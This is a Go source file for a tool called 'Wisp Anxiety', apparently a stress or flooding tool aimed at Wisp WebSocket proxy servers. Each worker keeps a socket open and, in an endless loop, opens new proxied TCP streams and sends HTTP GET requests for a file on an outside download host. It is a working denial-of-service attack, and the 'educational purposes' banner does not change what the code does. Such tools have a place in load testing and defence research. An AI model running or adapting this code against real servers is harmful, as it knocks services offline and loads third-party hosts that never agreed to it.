package main

import (
	"flag"
	"fmt"
	"net/http"
	"net/url"
	"os"
	"strconv"
	"sync/atomic"
	"time"
	"wispanxiety/wisp"

	"github.com/gorilla/websocket"
)

var (
	wispAddr  = flag.String("addr", "ws://localhost/wisp/", "http service address")
	httpUrl   = flag.String("dl", "http://dl.cros.download:8080/files/nissa/nissa.zip", "http page to download")
	debugLogs = flag.Bool("debug", false, "enable debug logs")
	conns     = flag.Int("conns", 1, "number of concurrent connections to maintain")
	errs      atomic.Uint64
	hits      atomic.Uint64
)

const ua = "Mozilla/5.0 (X11; CrOS x86_64 14541.0.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36"

func main() {
	flag.Parse()

	parsed, err := url.Parse(*httpUrl)
	if err != nil {
		fmt.Fprintf(os.Stderr, "[ERR] invalid url: %v\n", err)
		os.Exit(1)
	}

	if parsed.Scheme != "http" {
		fmt.Fprintf(os.Stderr, "[ERR] only http urls are supported\n")
		os.Exit(1)
	}

	port := parsed.Port()
	if port == "" {
		port = "80"
	}
	portNum, _ := strconv.Atoi(port)

	fmt.Println("Wisp Anxiety v1.1.0")
	fmt.Println("[!] STRICTLY FOR EDUCATIONAL PURPOSES. ONLY TEST ON LOCAL SERVERS YOUR OWN.")
	fmt.Printf("[INF] stressing: %s\n", *wispAddr)
	fmt.Printf("[INF] target: %s\n", *httpUrl)
	fmt.Printf("[INF] max connections: %d\n", *conns)
	fmt.Printf("[INF] ramp up: 1 connection every 1 second\n")

	// Pre-format packet
	packet := fmt.Sprintf("GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nAccept-language: en-US,en,q=0.5\r\nConnection: keep-alive\r\n\r\n", parsed.Path, parsed.Host, ua)
	packetBytes := []byte(packet)

	// Spawn workers sequentially
	go func() {
		for i := 0; i < *conns; i++ {
			go worker(parsed.Host, uint16(portNum), packetBytes)
			// Wait 1 second before opening the next connection
			time.Sleep(time.Second)
		}
	}()

	ticker := time.NewTicker(time.Second * 3)
	for range ticker.C {
		printStats()
	}
}

func printStats() {
	fmt.Printf("[STATS] hits: %d, errs: %d\n", hits.Load(), errs.Load())
}

// worker maintains a single persistent slot. If the connection dies, it reconnects.
func worker(host string, port uint16, packet []byte) {
	for {
		attempt(host, port, packet)
		// If attempt returns (connection broke), wait a bit before reconnecting
		time.Sleep(time.Second)
	}
}

func attempt(host string, port uint16, packet []byte) {
	h := make(http.Header)
	h.Set("User-Agent", ua)

	// 1. Dial
	c, res, err := websocket.DefaultDialer.Dial(*wispAddr, h)
	if err != nil {
		if res != nil {
			fmt.Fprintf(os.Stderr, "[ERR] dial status: %d\n", res.StatusCode)
		}
		fmt.Fprintf(os.Stderr, "[ERR] connection error: %v\n", err)
		errs.Add(1)
		return
	}
	defer c.Close()

	if *debugLogs {
		fmt.Println("[DBG] connected")
	}

	// 2. Read Pump
	// Necessary to keep the TCP window open.
	go func() {
		for {
			if _, _, err := c.ReadMessage(); err != nil {
				return
			}
		}
	}()

	// 3. Infinite Load Loop
	// We keep this specific WebSocket connection open and keep creating new streams on it.
	var sid uint32 = 0
	for {
		sid++

		// Send Connect (Open new stream on existing socket)
		err = wisp.WispSendConnect(c, sid, wisp.FIELD_TCP, host, port)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[ERR] wisp connect error: %v\n", err)
			errs.Add(1)
			return // Socket likely dead, return to worker() to reconnect
		}

		// Send HTTP Request
		err = wisp.WispSendData(c, sid, packet)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[ERR] wisp data error: %v\n", err)
			errs.Add(1)
			return // Socket likely dead
		}

		hits.Add(1)
	}
}
